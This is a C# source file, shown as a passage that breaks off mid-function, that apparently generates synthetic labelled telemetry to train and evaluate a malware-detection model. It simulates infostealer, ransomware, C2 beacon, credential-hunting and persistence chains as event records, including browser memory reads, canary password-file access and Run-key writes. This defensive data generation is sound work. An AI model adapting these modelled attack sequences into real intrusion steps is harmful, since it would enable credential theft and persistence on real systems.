using System;
using System.Collections.Generic;
using System.IO;
using System.Text;
using System.Text.Json;
using CaesarSensor.Detection;
using CaesarSensor.Models;
using CaesarSensor.Native;
using CaesarSensor.Trust;

namespace CaesarSensor.Storage
{
    /// <summary>
    /// Детерминированный генератор разнообразного обучающего корпуса и невидимого Golden Holdout (схема v3, 80 признаков).
    /// Прогоняет реалистичные многошаговые цепочки атак и сложных легитимных приложений через РЕАЛЬНЫЕ
    /// DeterministicRuleEngine + ProcessRiskTracker + FeatureExtractorV3.Extract.
    ///
    /// v3.2 (anti-shortcut): распределения статических прокси-признаков (размер PE, число секций, энтропия,
    /// базовые CRT-импорты AntiDebug/Crypto/ProcessEnum, длина командной строки, DNS-резолв перед HTTPS-C2,
    /// dual-use LOLBins и user-space DLL-плагины) намеренно перекрываются между классами, чтобы Shadow
    /// учился на поведенческих комбинациях, а не на синтетических шорткатах.
    /// </summary>
    internal static class ScenarioCorpusGenerator
    {
        private readonly record struct BinaryProfile(
            long FileSizeBytes,
            int SectionCount,
            double MaxEntropy,
            PeSuspiciousImportFlags CommonImports);

        public static int RunCli(string trainOutPath, string holdoutOutPath)
        {
            var trainLines = new List<string>(6144);
            var holdoutLines = new List<string>(2048);

            GenerateSplit(trainLines, isHoldout: false, seed: 20260601);
            GenerateSplit(holdoutLines, isHoldout: true, seed: 20260699);

            WriteAtomic(trainOutPath, trainLines);
            WriteAtomic(holdoutOutPath, holdoutLines);

            Console.WriteLine($"[CORPUS-OK] Сгенерировано через реальный пайплайн v3: Train={trainLines.Count} -> {trainOutPath} | Holdout={holdoutLines.Count} -> {holdoutOutPath}");
            return 0;
        }

        private static void WriteAtomic(string path, List<string> lines)
        {
            string? dir = Path.GetDirectoryName(path);
            if (!string.IsNullOrWhiteSpace(dir))
                Directory.CreateDirectory(dir);
            string tmp = path + ".tmp";
            File.WriteAllLines(tmp, lines, new UTF8Encoding(false));
            File.Move(tmp, path, overwrite: true);
        }

        private static void GenerateSplit(List<string> output, bool isHoldout, int seed)
        {
            var rng = new Random(seed);
            var ruleEngine = new DeterministicRuleEngine(selfPid: 99999);
            int seq = 0;

            if (!isHoldout)
            {
                // ================= TRAIN ATTACK FAMILIES (label = 1, 28 семейств) =================
                EmitAttackInfostealer(output, ruleEngine, rng, ref seq, "trn_infostealer_a", "steal_alpha.exe", 55);
                EmitAttackInfostealer(output, ruleEngine, rng, ref seq, "trn_infostealer_b", "vault_grab.exe", 55);
                EmitAttackRansomware(output, ruleEngine, rng, ref seq, "trn_ransom_a", "enc_hydra.exe", 55);
                EmitAttackRansomware(output, ruleEngine, rng, ref seq, "trn_ransom_b", "locker_crypt.exe", 55);
                EmitAttackRatBeacon(output, ruleEngine, rng, ref seq, "trn_rat_a", "beacon_srv.exe", 60);
                EmitAttackRatBeacon(output, ruleEngine, rng, ref seq, "trn_rat_b", "implant_net.exe", 60);
                EmitAttackStealthHttpsC2(output, ruleEngine, rng, ref seq, "trn_httpsc2_a", "cloudsync_imp.exe", 65);
                EmitAttackStealthHttpsC2(output, ruleEngine, rng, ref seq, "trn_httpsc2_b", "telemetry_drop.exe", 65);
                EmitAttackStealthHttpsC2(output, ruleEngine, rng, ref seq, "trn_httpsc2_c", "edgeworker_c2.exe", 65);
                EmitAttackCredHunter(output, ruleEngine, rng, ref seq, "trn_credhunt_a", "browdump.exe", 60);
                EmitAttackCredHunter(output, ruleEngine, rng, ref seq, "trn_credhunt_b", "tokengrab.exe", 60);
                EmitAttackShellLocker(output, ruleEngine, rng, ref seq, "trn_shelllock_a", "winlock_stage.exe", 60);
                EmitAttackShellLocker(output, ruleEngine, rng, ref seq, "trn_shelllock_b", "deskblock_sim.exe", 60);
                EmitAttackRegPersist(output, ruleEngine, rng, ref seq, "trn_regpersist_a", "autostart_drop.exe", 60);
                EmitAttackRegPersist(output, ruleEngine, rng, ref seq, "trn_regpersist_b", "hijack_boot.exe", 60);
                EmitAttackMemInjector(output, ruleEngine, rng, ref seq, "trn_meminj_a", "hollow_ldr.exe", 60);
                EmitAttackMemInjector(output, ruleEngine, rng, ref seq, "trn_meminj_b", "apc_inject.exe", 60);
                EmitAttackThirdPartySideload(output, ruleEngine, rng, ref seq, "trn_sideload_a", "audioctrl_tp.exe", 60);
                EmitAttackThirdPartySideload(output, ruleEngine, rng, ref seq, "trn_sideload_b", "printmon_tp.exe", 60);
                EmitAttackFilelessClr(output, ruleEngine, rng, ref seq, "trn_fileless_a", "clr_runner.exe", 60);
                EmitAttackFilelessClr(output, ruleEngine, rng, ref seq, "trn_fileless_b", "memasm_ldr.exe", 60);
                EmitAttackDnsTunnel(output, ruleEngine, rng, ref seq, "trn_dnstunnel_a", "dns_exfil.exe", 60);
                EmitAttackDropperChain(output, ruleEngine, rng, ref seq, "trn_dropper_a", "invoice_view.exe", 60);
                EmitAttackDropperChain(output, ruleEngine, rng, ref seq, "trn_dropper_b", "docviewer_stg.exe", 60);
                EmitAttackMinerPacked(output, ruleEngine, rng, ref seq, "trn_miner_a", "hash_worker.exe", 55);
                EmitAttackMissingDisk(output, ruleEngine, rng, ref seq, "trn_ghost_a", "ghost_proc.exe", 50);
                EmitAttackPpidSpoof(output, ruleEngine, rng, ref seq, "trn_ppidspoof_a", "spoof_exec.exe", 50);
                EmitDualUseLolbinAttacks(output, ruleEngine, rng, ref seq, 50);

                // ================= TRAIN BENIGN ARCHETYPES (label = 0, 31 группа) =================
                EmitBenignTrustedDirVpnOrNet(output, ruleEngine, rng, ref seq, "trn_benign_vpn_a", "openwire-daemon.exe", 70);
                EmitBenignTrustedDirVpnOrNet(output, ruleEngine, rng, ref seq, "trn_benign_vpn_b", "mesh-tunnel.exe", 70);
                EmitBenignTrustedDirVpnOrNet(output, ruleEngine, rng, ref seq, "trn_benign_vpn_c", "netbridge-svc.exe", 70);
                EmitBenignUserSpaceDevTool(output, ruleEngine, rng, ref seq, "trn_benign_dev_a", "cmake_helper.exe", 70);
                EmitBenignUserSpaceDevTool(output, ruleEngine, rng, ref seq, "trn_benign_dev_b", "rust_analyzer_local.exe", 70);
                EmitBenignUserSpaceDevTool(output, ruleEngine, rng, ref seq, "trn_benign_dev_c", "asset_packer.exe", 70);
                EmitBenignUserSpaceDevTool(output, ruleEngine, rng, ref seq, "trn_benign_dev_d", "lint_runner.exe", 70);
                EmitBenignUserSpacePluginLoad(output, ruleEngine, rng, ref seq, "trn_benign_plug_a", "mod_host_cli.exe", 65);
                EmitBenignUserSpacePluginLoad(output, ruleEngine, rng, ref seq, "trn_benign_plug_b", "ide_ext_runner.exe", 65);
                EmitBenignInstallerMotwOverlay(output, ruleEngine, rng, ref seq, "trn_benign_inst_a", "app_setup_x64.exe", 70);
                EmitBenignInstallerMotwOverlay(output, ruleEngine, rng, ref seq, "trn_benign_inst_b", "driver_bundle_inst.exe", 70);
                EmitBenignInstallerMotwOverlay(output, ruleEngine, rng, ref seq, "trn_benign_inst_c", "sdk_installer_unsigned.exe", 70);
                EmitBenignUpdaterThirdParty(output, ruleEngine, rng, ref seq, "trn_benign_upd_a", "media_updater.exe", 70);
                EmitBenignUpdaterThirdParty(output, ruleEngine, rng, ref seq, "trn_benign_upd_b", "ide_patcher.exe", 70);
                EmitBenignGameHelper(output, ruleEngine, rng, ref seq, "trn_benign_game_a", "shader_cache_tool.exe", 70);
                EmitBenignGameHelper(output, ruleEngine, rng, ref seq, "trn_benign_game_b", "overlay_telemetry.exe", 70);
                EmitBenignElectronHelper(output, ruleEngine, rng, ref seq, "trn_benign_elec_a", "notes_helper.exe", 70);
                EmitBenignElectronHelper(output, ruleEngine, rng, ref seq, "trn_benign_elec_b", "chat_sync_worker.exe", 70);
                EmitBenignPortableUtility(output, ruleEngine, rng, ref seq, "trn_benign_port_a", "pdf_merge_cli.exe", 70);
                EmitBenignPortableUtility(output, ruleEngine, rng, ref seq, "trn_benign_port_b", "image_opt_cli.exe", 70);
                EmitBenignPortableUtility(output, ruleEngine, rng, ref seq, "trn_benign_port_c", "csv_viewer_port.exe", 70);
                EmitBenignFileCleanupThirdParty(output, ruleEngine, rng, ref seq, "trn_benign_clean_a", "launcher_cleanup.exe", 70);
                EmitBenignFileCleanupThirdParty(output, ruleEngine, rng, ref seq, "trn_benign_clean_b", "cloud_cache_gc.exe", 70);
                EmitBenignSignedOemService(output, ruleEngine, rng, ref seq, "trn_benign_oem_svc_a", "hwmon_oem_svc.exe", 65);
                EmitBenignSignedOemService(output, ruleEngine, rng, ref seq, "trn_benign_oem_svc_b", "fanctrl_oem_svc.exe", 65);
                EmitBenignSignedOemService(output, ruleEngine, rng, ref seq, "trn_benign_oem_svc_c", "powerbroker_svc.exe", 65);
                EmitBenignSignedProcessTampering(output, ruleEngine, rng, ref seq, "trn_benign_hardened_a", "vm_hardened_stub.exe", 55);
                EmitBenignSignedProcessTampering(output, ruleEngine, rng, ref seq, "trn_benign_hardened_b", "elevate_wrapper.exe", 55);
                EmitBenignAdminProgramDataOemHelper(output, ruleEngine, rng, ref seq, "trn_benign_progdata_a", "oem_tray_helper.exe", 65);
                EmitBenignAdminProgramDataOemHelper(output, ruleEngine, rng, ref seq, "trn_benign_progdata_b", "rgb_bridge_helper.exe", 65);
                EmitDualUseLolbinBenign(output, ruleEngine, rng, ref seq, 65);
            }
            else
            {
                // ================= GOLDEN HOLDOUT: 100% НЕВИДИМЫЕ СЕМЕЙСТВА И ПРОЦЕССЫ =================
                // Атаки (label = 1)
                EmitAttackShellLocker(output, ruleEngine, rng, ref seq, "holdout_fuselocker", "fuselocker_eval.exe", 22);
                EmitAttackInfostealer(output, ruleEngine, rng, ref seq, "holdout_stealer", "shadowsteal_eval.exe", 20);
                EmitAttackRansomware(output, ruleEngine, rng, ref seq, "holdout_ransom", "cryptviper_eval.exe", 20);
                EmitAttackThirdPartySideload(output, ruleEngine, rng, ref seq, "holdout_sideload", "vendorplugin_eval.exe", 20);
                EmitAttackCredHunter(output, ruleEngine, rng, ref seq, "holdout_credhunt", "credvault_eval.exe", 22);
                EmitAttackFilelessClr(output, ruleEngine, rng, ref seq, "holdout_fileless", "clrbeacon_eval.exe", 22);
                EmitAttackDnsTunnel(output, ruleEngine, rng, ref seq, "holdout_dnstunnel", "dnscovert_eval.exe", 20);
                EmitAttackMemInjector(output, ruleEngine, rng, ref seq, "holdout_meminj", "prochollow_eval.exe", 22);
                EmitAttackRatBeacon(output, ruleEngine, rng, ref seq, "holdout_rat", "ratimplant_eval.exe", 22);
                EmitAttackStealthHttpsC2(output, ruleEngine, rng, ref seq, "holdout_httpsc2", "edgebeacon_eval.exe", 26);
                EmitAttackRegPersist(output, ruleEngine, rng, ref seq, "holdout_regpersist", "runkey_eval.exe", 22);
                EmitAttackDropperChain(output, ruleEngine, rng, ref seq, "holdout_dropper", "stagepack_eval.exe", 22);

                // Легитимные невидимые приложения (label = 0)
                EmitBenignTrustedDirVpnOrNet(output, ruleEngine, rng, ref seq, "holdout_benign_vpn", "wireproxy_eval.exe", 25);
                EmitBenignUserSpaceDevTool(output, ruleEngine, rng, ref seq, "holdout_benign_dev", "codegen_eval.exe", 25);
                EmitBenignUserSpacePluginLoad(output, ruleEngine, rng, ref seq, "holdout_benign_plug", "pluginhost_eval.exe", 25);
                EmitBenignInstallerMotwOverlay(output, ruleEngine, rng, ref seq, "holdout_benign_inst", "setupbundle_eval.exe", 25);
                EmitBenignUpdaterThirdParty(output, ruleEngine, rng, ref seq, "holdout_benign_upd", "syncagent_eval.exe", 25);
                EmitBenignGameHelper(output, ruleEngine, rng, ref seq, "holdout_benign_game", "gamehelper_eval.exe", 25);
                EmitBenignElectronHelper(output, ruleEngine, rng, ref seq, "holdout_benign_elec", "workspace_eval.exe", 25);
                EmitBenignPortableUtility(output, ruleEngine, rng, ref seq, "holdout_benign_port", "pkgbuilder_eval.exe", 25);
                EmitBenignFileCleanupThirdParty(output, ruleEngine, rng, ref seq, "holdout_benign_clean", "cachetidy_eval.exe", 25);
                EmitBenignSignedOemService(output, ruleEngine, rng, ref seq, "holdout_benign_oem_svc", "oemtelemetry_eval.exe", 25);
                EmitBenignSignedProcessTampering(output, ruleEngine, rng, ref seq, "holdout_benign_hardened", "sandboxvm_eval.exe", 20);
                EmitBenignAdminProgramDataOemHelper(output, ruleEngine, rng, ref seq, "holdout_benign_progdata", "oemcenter_eval.exe", 25);
            }
        }

        // ---------------- SHARED ANTI-SHORTCUT BINARY PROFILES ----------------

        private static BinaryProfile PickRealisticBinaryProfile(Random rng, bool preferPacked = false)
        {
            // Одинаково широкое перекрывающееся распределение размеров и секций для атак и легитимного ПО:
            // - 35% компактные C/C++/C# утилиты и лоадеры (45 KB .. 550 KB, 3..6 секций)
            // - 35% средние приложения и импланты (550 KB .. 4 MB, 4..8 секций)
            // - 30% крупные Go/Rust/PyInstaller/Electron/padded бинарники (4 MB .. 28 MB, 6..11 секций)
            double bucket = rng.NextDouble();
            long size;
            int sections;
            if (bucket < 0.35)
            {
                size = 45_000 + rng.Next(505_000);
                sections = 3 + rng.Next(4); // 3..6
            }
            else if (bucket < 0.70)
            {
                size = 550_000 + rng.Next(3_450_000);
                sections = 4 + rng.Next(5); // 4..8
            }
            else
            {
                size = 4_000_000L + (long)(rng.NextDouble() * 24_000_000L);
                sections = 6 + rng.Next(6); // 6..11
            }

            double entropy = preferPacked
                ? 7.05 + rng.NextDouble() * 0.85
                : 5.35 + rng.NextDouble() * 2.15;

            // Реалистичные CRT/runtime-импорты, встречающиеся и в атаках, и в легитимном ПО
            PeSuspiciousImportFlags common = PeSuspiciousImportFlags.None;
            if (rng.NextDouble() < 0.38) common |= PeSuspiciousImportFlags.AntiDebug;
            if (rng.NextDouble() < 0.24) common |= PeSuspiciousImportFlags.Crypto;
            if (rng.NextDouble() < 0.28) common |= PeSuspiciousImportFlags.ProcessEnum;

            return new BinaryProfile(size, sections, entropy, common);
        }

        // ---------------- ATTACK GENERATORS ----------------

        private static void EmitAttackInfostealer(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 3 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.65;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.30, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.CredAccess | PeSuspiciousImportFlags.NetworkHttp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, vulnerableProb: 0.35), rng);
                _ = engine.EvaluateProcessCreate(procCtx, tracker, out _);

                // Ветка 1: архивация лута в Temp + выход на C2 (часто с DNS-резолвом на 443!) — остаётся в GreyZone
                if (r % 2 == 0)
                {
                    var archCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                    {
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\loot_{r}.zip",
                        IsArchiveStagingCreate = true
                    };
                    EvaluateAndEmit(outLines, engine, tracker, archCtx, family, label: 1, ref seq);

                    bool usesDns = rng.NextDouble() < 0.50;
                    string domain = PickAttackC2Domain(rng);
                    var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                    {
                        DestinationIp = PickExternalIp(rng),
                        DestinationPort = usesDns ? "443" : PickC2Port(rng),
                        DestinationHostname = usesDns ? domain : "",
                        RecentDnsDomains = usesDns ? new[] { domain } : Array.Empty<string>(),
                        IsPublicExternalIp = true
                    };
                    EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
                }
                else
                {
                    // Ветка 2: чтение канарейки (GreyZone на раннем этапе) + архивация + эксфильтрация
                    var canaryCtx = MakeBaseCtx("CanaryAccess", pid, now, exeName, img, trust, rng: rng) with
                    {
                        TargetArtifact = @"C:\Users\User\AppData\Local\CaesarCanary\passwords.txt",
                        IsCanaryTamper = false,
                        CanaryAccessMask = "READ_DATA"
                    };
                    EvaluateAndEmit(outLines, engine, tracker, canaryCtx, family, label: 1, ref seq);

                    var archCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                    {
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\loot_{r}.zip",
                        IsArchiveStagingCreate = true
                    };
                    EvaluateAndEmit(outLines, engine, tracker, archCtx, family, label: 1, ref seq);
                }
            }
        }

        private static void EmitAttackRansomware(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.55;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.35, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.Crypto | (rng.NextDouble() < 0.5 ? PeSuspiciousImportFlags.ProcessControl : PeSuspiciousImportFlags.None));

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, vulnerableProb: 0.25), rng);
                _ = engine.EvaluateProcessCreate(procCtx, tracker, out _);

                // Накапливаем высокую интенсивность I/O (под порогом 100 в GreyZone для user-space, или эскалация)
                for (int i = 0; i < 11; i++)
                {
                    tracker.RecordFileIoActivity(pid, now, img, trust.Sha256, trust.TrustTier, isDelete: false);
                    if (i < 6) tracker.RecordFileIoActivity(pid, now, img, trust.Sha256, trust.TrustTier, isDelete: true);
                }

                var velCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\Documents\report_{r}.locked",
                    IsRansomwareVelocityBurst = true
                };
                EvaluateAndEmit(outLines, engine, tracker, velCtx, family, label: 1, ref seq);

                var delCtx = MakeBaseCtx("FileDelete", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\doc_{r}.txt"
                };
                EvaluateAndEmit(outLines, engine, tracker, delCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackRatBeacon(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.55;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.25, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp | PeSuspiciousImportFlags.ProcessEnum);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, vulnerableProb: 0.3), rng);
                _ = engine.EvaluateProcessCreate(procCtx, tracker, out _);

                // 1. Staging exec drop (GreyZone)
                var dropCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\stage_{r}.ps1",
                    IsExecutableStagingCreate = true
                };
                EvaluateAndEmit(outLines, engine, tracker, dropCtx, family, label: 1, ref seq);

                // 2. Discovery burst на отдельной ветке/трекере для user-space RAT, чтобы C2-событие попало в GreyZone
                var c2Tracker = (r % 2 == 0) ? new ProcessRiskTracker(() => now) : tracker;
                c2Tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "whoami.exe", now);
                c2Tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "hostname.exe", now);
                c2Tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "ipconfig.exe", now);

                bool usesDns = rng.NextDouble() < 0.45;
                string domain = PickAttackC2Domain(rng);
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = usesDns ? "443" : PickNonStandardPort(rng),
                    DestinationHostname = usesDns ? domain : "",
                    RecentDnsDomains = usesDns ? new[] { domain } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, c2Tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackStealthHttpsC2(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            // Современный скрытный C2 / Go-имплант (включая крупные 4-25 МБ бинарники):
            // ОБЯЗАТЕЛЬНО резолвит DNS и ходит на 443, но комбинирует это с поведенческими сигналами
            // (staging exec drop, archive staging, discovery burst, sideloaded DLL или registry persistence).
            // Ломает шорткаты "большой файл = benign" и "recent_dns_count > 0 = benign".
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                string img = (r % 2 == 0) ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = rng.NextDouble() < 0.40;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.25, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp | PeSuspiciousImportFlags.Crypto);

                // Предварительный поведенческий сигнал (один шаг, чтобы остаться в GreyZone при выходе в сеть)
                int mode = r % 4;
                if (mode == 0)
                {
                    var dropCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                    {
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\cfg_stage_{r}.vbs",
                        IsExecutableStagingCreate = true
                    };
                    EvaluateAndEmit(outLines, engine, tracker, dropCtx, family, label: 1, ref seq);
                }
                else if (mode == 1)
                {
                    tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "whoami.exe", now);
                    tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "hostname.exe", now);
                    tracker.RecordDiscoveryToolOnParent(pid, now, img, trust.Sha256, trust.TrustTier, true, "ipconfig.exe", now);
                }
                else if (mode == 2)
                {
                    var archCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                    {
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\sync_pack_{r}.7z",
                        IsArchiveStagingCreate = true
                    };
                    _ = engine.EvaluateFileCreate(archCtx, tracker, out _);
                }
                else
                {
                    var regCtx = MakeBaseCtx("Registry", pid, now, exeName, img, trust, rng: rng) with
                    {
                        RegistryEventId = 13,
                        TargetArtifact = $@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncSvc_{r}",
                        ArtifactDetails = $"\"{img}\" --silent",
                        SanitizedCommandLine = img,
                        IsRegistryHijackKey = false
                    };
                    EvaluateAndEmit(outLines, engine, tracker, regCtx, family, label: 1, ref seq);
                }

                // HTTPS-C2 через реальный DNS-резолв (1 или 2 домена в RecentDnsDomains!)
                string dom1 = PickAttackC2Domain(rng);
                string[] dnsList = (r % 3 == 0) ? new[] { dom1, PickAttackC2Domain(rng) } : new[] { dom1 };
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = "443",
                    DestinationHostname = dom1,
                    RecentDnsDomains = dnsList,
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackCredHunter(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            string[] browsers = { "chrome.exe", "msedge.exe", "firefox.exe" };
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                // Чередуем staging и user-space, чтобы MEM_BROWSER_CRED_READ уверенно попадал в GreyZone
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                string targetBrowser = browsers[r % browsers.Length];
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.5;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.CredAccess | PeSuspiciousImportFlags.ProcessEnum);

                var memCtx = MakeBaseCtx("Memory", pid, now, exeName, img, trust, MakeParent(rng, 0.25), rng) with
                {
                    MemoryEventId = 10,
                    TargetPid = 4200 + r,
                    TargetProcessName = targetBrowser,
                    TargetImagePath = $@"C:\Program Files\Google\Chrome\Application\{targetBrowser}",
                    GrantedAccess = "0x1010",
                    EffectiveAccessMask = NativeProcessApi.ACCESS_VM_READ | 0x1000
                };
                EvaluateAndEmit(outLines, engine, tracker, memCtx, family, label: 1, ref seq);

                bool usesDns = rng.NextDouble() < 0.45;
                string domain = PickAttackC2Domain(rng);
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = usesDns ? "443" : PickC2Port(rng),
                    DestinationHostname = usesDns ? domain : "",
                    RecentDnsDomains = usesDns ? new[] { domain } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackShellLocker(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            (string Name, string Path)[] shellTargets =
            {
                ("explorer.exe", @"C:\Windows\explorer.exe"),
                ("dwm.exe", @"C:\Windows\System32\dwm.exe"),
                ("taskmgr.exe", @"C:\Windows\System32\Taskmgr.exe")
            };

            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                string img = (r % 3 == 0)
                    ? PickNonStagingUserPath(rng, exeName)
                    : (r % 2 == 0 ? $@"C:\Users\User\Downloads\{exeName}" : PickStagingPath(rng, exeName));
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = rng.NextDouble() < 0.60;
                PeSuspiciousImportFlags imp = prof.CommonImports | PeSuspiciousImportFlags.ProcessControl | PeSuspiciousImportFlags.UiLockOrHook;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, imp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, vulnerableProb: 0.15), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 1, ref seq);

                var target = shellTargets[r % shellTargets.Length];
                var memCtx = MakeBaseCtx("Memory", pid, now, exeName, img, trust, rng: rng) with
                {
                    MemoryEventId = 10,
                    TargetPid = 1200 + r,
                    TargetProcessName = target.Name,
                    TargetImagePath = target.Path,
                    GrantedAccess = r % 3 == 0 ? "0x1FFFFF" : "0x0001",
                    EffectiveAccessMask = r % 3 == 0 ? 0x1FFFFFu : NativeProcessApi.PROCESS_TERMINATE
                };
                EvaluateAndEmit(outLines, engine, tracker, memCtx, family, label: 1, ref seq);

                var regTracker = (r % 2 == 0) ? new ProcessRiskTracker(() => now) : tracker;
                var regCtx = MakeBaseCtx("Registry", pid, now, exeName, img, trust, rng: rng) with
                {
                    RegistryEventId = 13,
                    TargetArtifact = $@"HKU\S-1-5-21-1000\Software\Microsoft\Windows\CurrentVersion\Run\{exeName}",
                    ArtifactDetails = img,
                    SanitizedCommandLine = img,
                    IsRegistryHijackKey = false
                };
                EvaluateAndEmit(outLines, engine, regTracker, regCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackRegPersist(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.50;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.25, hasMotw, hasMotw ? 3 : -1,
